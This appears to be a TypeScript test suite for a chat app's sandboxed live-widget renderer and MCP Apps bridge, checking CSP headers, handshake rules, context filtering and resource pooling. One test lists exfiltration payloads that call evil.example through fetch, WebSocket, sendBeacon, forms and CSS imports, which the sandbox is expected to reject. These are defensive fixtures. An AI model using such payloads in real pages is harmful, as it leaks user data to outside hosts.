import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import {
  GENUI_LIVE_DOC_BASE_URL,
  GENUI_LIVE_RUNTIME_BASE_URL,
  GENUI_POOL_MAX_INLINE_WEB,
  GENUI_POOL_MAX_INTERACTIVE_LIVE,
  GenUiLiveHeightPolicy,
  GenUiLivePoolPolicy,
  defaultGenUiLiveThemeTokens,
  genUiLiveThemeTokenMap,
  prepareGenUiLiveInlineDocument,
  resolveGenUiLiveRuntimeAsset,
} from '../main/ets/chat/genui_live.ts';
import type { GenUiLiveRuntimeName } from '../main/ets/chat/genui_live.ts';
import {
  GENUI_MCP_PROTOCOL_VERSION,
  GenUiMcpAppsBridge,
  filterGenUiMcpModelContext,
} from '../main/ets/chat/genui_mcp_apps.ts';
import type { GenUiMcpOutboundNotification, GenUiMcpPendingMessageConfirmation } from '../main/ets/chat/genui_mcp_apps.ts';
import { GenUiStreamReducer, fromRenderLiveToolInput } from '../main/ets/chat/genui_reducer.ts';
import { makeGenerativeUiSetting } from '../main/ets/chat/genui_planner.ts';
import { GenUiTurnArbiter, executeRenderLiveWidgetToolCall } from '../main/ets/chat/genui_turn.ts';

const ALL_RUNTIMES: ReadonlySet<GenUiLiveRuntimeName> = new Set<GenUiLiveRuntimeName>(['three', 'motion', 'lucide']);

test('bundled rawfile/genui offline runtimes exist on disk and prepareGenUiLiveInlineDocument builds strict zero-network CSP sandbox', () => {
  const rawfileDir = path.resolve(process.cwd(), '../entry/src/main/resources/rawfile/genui');
  for (const name of ['three', 'motion', 'lucide'] as const) {
    const filePath = path.join(rawfileDir, `${name}.min.js`);
    assert.equal(fs.existsSync(filePath), true, `${name}.min.js must be bundled in rawfile/genui`);
    assert.ok(fs.statSync(filePath).size > 10_000, `${name}.min.js must be non-empty`);
    assert.equal(resolveGenUiLiveRuntimeAsset(`amber-full-html://runtime/${name}.min.js`), name);
    assert.equal(resolveGenUiLiveRuntimeAsset(`https://amberagent.local/full-html/${name}.min.js`), name);
    assert.equal(resolveGenUiLiveRuntimeAsset(`https://amberagent.local/guizang/${name}.min.js`), name);
  }
  assert.equal(resolveGenUiLiveRuntimeAsset('https://cdn.jsdelivr.net/npm/three/build/three.min.js'), null);

  const canvasHtml = '<canvas id="c" width="240" height="160"></canvas><script>const ctx = c.getContext("2d"); ctx.fillRect(0,0,100,100);</script>';
  const prep = prepareGenUiLiveInlineDocument({
    rawHtml: canvasHtml,
    runtimes: ['three', 'THREE'],
    theme: defaultGenUiLiveThemeTokens(true),
    channelToken: 'tok-abc',
    nonce: 'nonce123456',
    documentId: 'doc_1',
    availableRuntimes: ALL_RUNTIMES,
  });
  assert.equal(prep.valid, true);
  assert.ok(prep.prepared !== null);
  assert.equal(prep.prepared.documentUrl, `${GENUI_LIVE_DOC_BASE_URL}doc_1`);
  assert.deepEqual(prep.prepared.declaredRuntimes, ['three']);
  assert.match(prep.prepared.html, /<script nonce="nonce123456">/);
  assert.match(prep.prepared.html, new RegExp(GENUI_LIVE_RUNTIME_BASE_URL.replace(/\//g, '\\/') + 'three\\.min\\.js'));
  assert.match(prep.prepared.html, /RTCPeerConnection/);
  assert.match(prep.prepared.html, /sendBeacon/);

  const cspHeader = prep.prepared.responseHeaders.find((h) => h.headerKey === 'Content-Security-Policy')?.headerValue ?? '';
  assert.match(cspHeader, /default-src 'none'/);
  assert.match(cspHeader, /script-src 'nonce-nonce123456'/);
  assert.match(cspHeader, /sandbox allow-scripts; webrtc 'block', script-src 'unsafe-inline'/);
  const dnsHeader = prep.prepared.responseHeaders.find((h) => h.headerKey === 'X-DNS-Prefetch-Control')?.headerValue;
  assert.equal(dnsHeader, 'off');

  const motion = prepareGenUiLiveInlineDocument({
    rawHtml: '<script type="module">import { animate } from "https://amberagent.local/full-html/motion.min.js";</script><!-- <head> -->',
    runtimes: [],
    theme: defaultGenUiLiveThemeTokens(false),
    channelToken: 'tok-motion',
    nonce: 'nonce-motion',
    documentId: 'doc_motion',
    availableRuntimes: ALL_RUNTIMES,
  }).prepared;
  assert.deepEqual(motion?.declaredRuntimes, ['motion']);
  assert.ok(motion && motion.html.indexOf('RTCPeerConnection') < motion.html.indexOf('import { animate }'));

  // Missing runtime fails cleanly without network fallback
  const missingRt = prepareGenUiLiveInlineDocument({
    rawHtml: canvasHtml,
    runtimes: ['three'],
    theme: defaultGenUiLiveThemeTokens(false),
    channelToken: 'tok-2',
    nonce: 'nonce2',
    documentId: 'doc_2',
    availableRuntimes: new Set<GenUiLiveRuntimeName>(['lucide']),
  });
  assert.equal(missingRt.valid, false);
  assert.match(missingRt.reason ?? '', /missing bundled offline runtime: three/);
});

test('offline live sandbox rejects every network, CDN, inline event, frame, form, WebRTC and beacon bypass vector', () => {
  const vectors: string[] = [
    '<script src="https://cdn.example.com/lib.js"></script>',
    '<script>fetch("https://evil.example/leak")</script>',
    '<script>new XMLHttpRequest().open("GET","https://evil.example")</script>',
    '<script>new WebSocket("wss://evil.example")</script>',
    '<script>new RTCPeerConnection()</script>',
    '<script>navigator.sendBeacon("https://evil.example","x")</script>',
    '<script>new EventSource("https://evil.example")</script>',
    '<iframe src="about:blank"></iframe>',
    '<form action="https://evil.example"></form>',
    '<button onclick="alert(1)">x</button>',
    '<svg><script>alert(1)</script></svg>',
    '<style>@import "https://evil.example/a.css";</style>',
    '<style>body{background:url(https://evil.example/bg.png)}</style>',
    '<img src="amber-full-html-resource://image/abc">',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    '<link rel="stylesheet" href="https://evil.example/s.css">',
    '<script>import("https://evil.example/m.js")</script>',
  ];
  for (const html of vectors) {
    const res = prepareGenUiLiveInlineDocument({
      rawHtml: html,
      runtimes: [],
      theme: defaultGenUiLiveThemeTokens(false),
      channelToken: 'tok',
      nonce: 'n1',
      documentId: 'd1',
      availableRuntimes: ALL_RUNTIMES,
    });
    assert.equal(res.valid, false, `must reject: ${html}`);
  }

  // Disabled live switch returns disabled failure without creating surface
  const settingOff = makeGenerativeUiSetting({ enableLiveWidgets: false });
  const execOff = executeRenderLiveWidgetToolCall(
    JSON.stringify({ fallback: '摘要', html: '<div>ok</div>' }),
    'c-off', 'm1', settingOff, new GenUiTurnArbiter({ conversationId: 'c', branchNodeId: 'b', triggeringUserMessageId: 'u' }), true,
  );
  assert.equal(execOff.ok, false);
  assert.match(execOff.failureReason ?? '', /disabled/);

  // Valid live tool input normalizes & deduplicates runtimes
  const liveTool = fromRenderLiveToolInput(
    JSON.stringify({ fallback: '3D 演示', html: '<canvas id="gl"></canvas>', runtime: ['Three', 'three', 'lucide'] }),
    'live_1', 'm1', 'c1', 1, 12000,
  );
  assert.equal(liveTool.valid, true);
  assert.deepEqual(liveTool.snapshot?.live?.['runtime'], ['three', 'lucide']);

  // Live JSONL fence stays skeleton before seal and rejects duplicate /live/html
  const liveReducer = new GenUiStreamReducer({ surfaceId: 'fence_live', allowLiveMode: true });
  liveReducer.applyNormalizedLine('{"v":2,"op":"open","mode":"live","fallback":"物理模拟"}');
  liveReducer.applyNormalizedLine('{"op":"patch","ops":[{"op":"add","path":"/live/html","value":"<canvas></canvas>"}]}');
  assert.deepEqual(liveReducer.currentState().snapshot?.live, {}, 'must stay skeleton before seal');
  liveReducer.applyNormalizedLine('{"op":"patch","ops":[{"op":"add","path":"/live/html","value":"<div>dup</div>"}]}');
  assert.ok(liveReducer.currentState().diagnostics.codes.includes('duplicate_live_html'));
  liveReducer.applyNormalizedLine('{"op":"seal"}');
  assert.equal(liveReducer.currentState().isSealed, true);
  assert.equal(liveReducer.currentState().snapshot?.live?.['html'], '<canvas></canvas>');
});

test('MCP Apps Bridge enforces handshake, 13 methods, error codes, context filtering, confirmation cancel and tools/call denial', () => {
  const notifications: GenUiMcpOutboundNotification[] = [];
  const confirmations: GenUiMcpPendingMessageConfirmation[] = [];
  const syncedStates: string[] = [];
  let reportedHeight = 0;
  let currentMode: 'inline' | 'fullscreen' = 'inline';
  let initializedCount = 0;

  const theme = defaultGenUiLiveThemeTokens(false);
  const bridge = new GenUiMcpAppsBridge(
    {
      theme: 'light',
      styles: genUiLiveThemeTokenMap(theme),
      viewportWidth: 390,
      safeAreaTop: 44,
      safeAreaBottom: 24,
      displayMode: 'inline',
      platform: 'harmony',
      surfaceId: 'live_1',
      revision: 1,
    },
    {
      onInitialized: () => { initializedCount++; },
      onSizeChanged: (h) => { reportedHeight = h; },
      onRequestDisplayMode: (m) => { currentMode = m; return currentMode; },
      onMessageRequested: (c) => { confirmations.push(c); return true; },
      onLiveStateSynced: (s) => { syncedStates.push(s); },
      onDeliverNotification: (n) => { notifications.push(n); },
    },
  );

  const gen1 = bridge.beginGeneration('secret-token-1');

  // Wrong token rejected (-32001)
  const badTok = JSON.parse(bridge.handleProxyEnvelope('wrong', '{"jsonrpc":"2.0","id":1,"method":"ui/initialize"}', gen1)!) as Record<string, unknown>;
  assert.equal((badTok['error'] as Record<string, unknown>)['code'], -32001);

  // Business call before handshake rejected (-32001), zero side effects
  const earlyMsg = bridge.handleInboundMessage({ jsonrpc: '2.0', id: 1, method: 'ui/message', params: { text: 'hi' } }, gen1);
  assert.equal((earlyMsg?.['error'] as Record<string, unknown>)['code'], -32001);
  assert.equal(confirmations.length, 0);

  // Queue outbound notifications before initialized -> flushed only after initialized
  bridge.sendToolInputPartial({ step: 1 });
  bridge.sendToolInput({ query: 'sim' });
  bridge.sendToolResult({ ok: true });
  assert.equal(notifications.length, 0);

  // Handshake: ui/initialize
  const initRes = bridge.handleInboundMessage({
    jsonrpc: '2.0',
    id: 'init-1',
    method: 'ui/initialize',
    params: { protocolVersion: GENUI_MCP_PROTOCOL_VERSION },
  }, gen1);
  const resultObj = initRes?.['result'] as Record<string, unknown>;
  assert.equal(resultObj['protocolVersion'], GENUI_MCP_PROTOCOL_VERSION);
  const caps = resultObj['hostCapabilities'] as Record<string, unknown>;
  assert.equal('tools/call' in caps, false);
  assert.equal(caps['updateModelContext'], true);
  assert.equal(caps['message'], true);

  // Re-handshake rejected (-32602)
  const reInit = bridge.handleInboundMessage({
    jsonrpc: '2.0', id: 'init-2', method: 'ui/initialize', params: { protocolVersion: GENUI_MCP_PROTOCOL_VERSION },
  }, gen1);
  assert.equal((reInit?.['error'] as Record<string, unknown>)['code'], -32602);

  // Complete handshake with notification (no response!)
  const ack = bridge.handleInboundMessage({ jsonrpc: '2.0', method: 'ui/notifications/initialized', params: {} }, gen1);
  assert.equal(ack, null);
  assert.equal(initializedCount, 1);
  assert.equal(notifications.length, 3);

  // Typed ID dedup: number 99 vs string "99" are distinct, repeating 99 fails (-32600)
  const dmNum = bridge.handleInboundMessage({ jsonrpc: '2.0', id: 99, method: 'ui/request-display-mode', params: { mode: 'fullscreen' } }, gen1);
  assert.equal((dmNum?.['result'] as Record<string, unknown>)['mode'], 'fullscreen');
  const dmStr = bridge.handleInboundMessage({ jsonrpc: '2.0', id: '99', method: 'ui/request-display-mode', params: { mode: 'inline' } }, gen1);
  assert.equal((dmStr?.['result'] as Record<string, unknown>)['mode'], 'inline');
  const dmDup = bridge.handleInboundMessage({ jsonrpc: '2.0', id: 99, method: 'ui/request-display-mode', params: { mode: 'fullscreen' } }, gen1);
  assert.equal((dmDup?.['error'] as Record<string, unknown>)['code'], -32600);

  // tools/call denied (-32001), unknown method (-32601)
  const toolsCall = bridge.handleInboundMessage({ jsonrpc: '2.0', id: 100, method: 'tools/call', params: { name: 'file_read' } }, gen1);
  assert.equal((toolsCall?.['error'] as Record<string, unknown>)['code'], -32001);
  const unknown = bridge.handleInboundMessage({ jsonrpc: '2.0', id: 101, method: 'ui/unknown', params: {} }, gen1);
  assert.equal((unknown?.['error'] as Record<string, unknown>)['code'], -32601);

  // Model context strips sensitive keys and clamps strings
  const ctxRes = bridge.handleInboundMessage({
    jsonrpc: '2.0',
    id: 102,
    method: 'ui/update-model-context',
    params: { content: { speed: 2.5, token: 'secret', cookie: 'c', password: 'p', dom: '<div/>', note: 'x'.repeat(600) } },
  }, gen1);
  assert.equal((ctxRes?.['result'] as Record<string, unknown>)['accepted'], true);
  assert.equal(bridge.stagedModelContext['speed'], 2.5);
  assert.equal('token' in bridge.stagedModelContext, false);
  assert.equal('password' in bridge.stagedModelContext, false);
  assert.equal((bridge.stagedModelContext['note'] as string).length, 512);
  assert.ok(filterGenUiMcpModelContext({ ok: true }) !== null);

  // ui/message requires native confirmation
  const msgRes = bridge.handleInboundMessage({
    jsonrpc: '2.0', id: 103, method: 'ui/message', params: { role: 'user', content: { type: 'text', text: '把参数改成 3.0' } },
  }, gen1);
  assert.equal((msgRes?.['result'] as Record<string, unknown>)['status'], 'pending_user_confirmation');
  assert.equal(confirmations.length, 1);
  assert.equal(confirmations[0].text, '把参数改成 3.0');

  // Notifications: size-changed & live-state-sync & host-context-changed
  assert.equal(bridge.handleInboundMessage({ jsonrpc: '2.0', method: 'ui/notifications/size-changed', params: { height: 310 } }, gen1), null);
  assert.equal(reportedHeight, 310);
  assert.equal(bridge.handleInboundMessage({ jsonrpc: '2.0', method: 'amber/live-state-sync', params: { stateJson: '{"a":1}' } }, gen1), null);
  assert.deepEqual(syncedStates, ['{"a":1}']);
  bridge.updateHostContext({ ...bridge.hostContext, theme: 'dark' });
  assert.equal(notifications[notifications.length - 1].method, 'ui/notifications/host-context-changed');

  // Stale generation (-32002) and teardown
  bridge.sendResourceTeardown();
  assert.equal(notifications[notifications.length - 1].method, 'ui/resource-teardown');
  const gen2 = bridge.beginGeneration('secret-token-2');
  assert.equal(gen2, gen1 + 1);
  const stale = bridge.handleInboundMessage({ jsonrpc: '2.0', id: 200, method: 'ui/request-display-mode', params: { mode: 'inline' } }, gen1);
  assert.equal((stale?.['error'] as Record<string, unknown>)['code'], -32002);
});

test('height policy clamps 96..440, ignores <=2 delta & stale generation, and locks oscillation; pool enforces 4/2 cap, 2s reclaim, pressure eviction, state LRU and 1 crash rebuild', () => {
  const hp = new GenUiLiveHeightPolicy(600, 220);
  assert.equal(hp.maxInlineHeight, 440, 'mobile cap must stay <= 440');
  assert.equal(hp.currentHeight, 220);
  assert.equal(hp.applyReportedHeight(222, 1, 1), null, '<=2 delta ignored');
  assert.equal(hp.applyReportedHeight(300, 1, 2), null, 'stale generation ignored');
  assert.equal(hp.applyReportedHeight(500, 2, 2), 440, 'clamped to 440');
  assert.equal(hp.exceedsInlineCap, true);

  // Oscillation lock at same width bucket
  const osc = new GenUiLiveHeightPolicy(440, 200);
  osc.updateWidth(360);
  assert.equal(osc.applyReportedHeight(260, 1, 1), 260);
  assert.equal(osc.applyReportedHeight(220, 1, 1), 220);
  assert.equal(osc.applyReportedHeight(270, 1, 1), 270);
  // 4th point reverses direction twice -> locks at max (270)
  osc.applyReportedHeight(230, 1, 1);
  assert.equal(osc.currentHeight, 270);
  assert.equal(osc.applyReportedHeight(240, 1, 1), null, 'locked against downward bounce');

  // Pool budget: mixed 5 cards (2 web previews + 3 Live) -> peaks <= 4/2
  const pool = new GenUiLivePoolPolicy(GENUI_POOL_MAX_INLINE_WEB, GENUI_POOL_MAX_INTERACTIVE_LIVE);
  assert.equal(pool.acquire('w1', 'web_preview', 100).granted, true);
  assert.equal(pool.acquire('w2', 'web_preview', 101).granted, true);
  assert.equal(pool.acquire('l1', 'live_interactive', 102).granted, true);
  assert.equal(pool.acquire('l2', 'live_interactive', 103, true).granted, true); // protected fullscreen
  assert.equal(pool.acquire('l3', 'live_interactive', 104).granted, false, 'both live slots visible/protected -> placeholder');
  assert.equal(pool.getPeakTotalWeb(), 4);
  assert.equal(pool.getPeakInteractiveLive(), 2);

  // Move l1 offscreen -> l3 can evict l1 without touching protected l2
  pool.setVisibility('l1', false, 200);
  const acq3 = pool.acquire('l3', 'live_interactive', 201);
  assert.equal(acq3.granted, true);
  assert.deepEqual(acq3.evictedSlotKeys, ['l1']);
  assert.equal(pool.hasSlot('l2'), true);

  // Offscreen 2s reclamation
  pool.setVisibility('w1', false, 1000);
  assert.deepEqual(pool.reclaimExpiredOffscreen(2500), []);
  assert.deepEqual(pool.reclaimExpiredOffscreen(3000), ['w1']);

  // Memory pressure evicts unprotected offscreen slots only
  pool.setVisibility('w2', false, 3100);
  assert.deepEqual(pool.evictUnderMemoryPressure(), ['w2']);
  assert.equal(pool.hasSlot('l2'), true);

  // Crash recovery: max 1 rebuild
  assert.equal(pool.recordRendererCrash('l3'), true);
  assert.equal(pool.recordRendererCrash('l3'), false);

  // State cache caps at 32 entries and 16 KiB per entry
  assert.equal(pool.saveState('too-big', JSON.stringify({ s: 'a'.repeat(17_000) })), false);
  for (let i = 0; i < 35; i++) {
    assert.equal(pool.saveState(`k${i}`, JSON.stringify({ i })), true);
  }
  assert.equal(pool.loadState('k0'), null);
  assert.equal(pool.loadState('k34'), '{"i":34}');
});
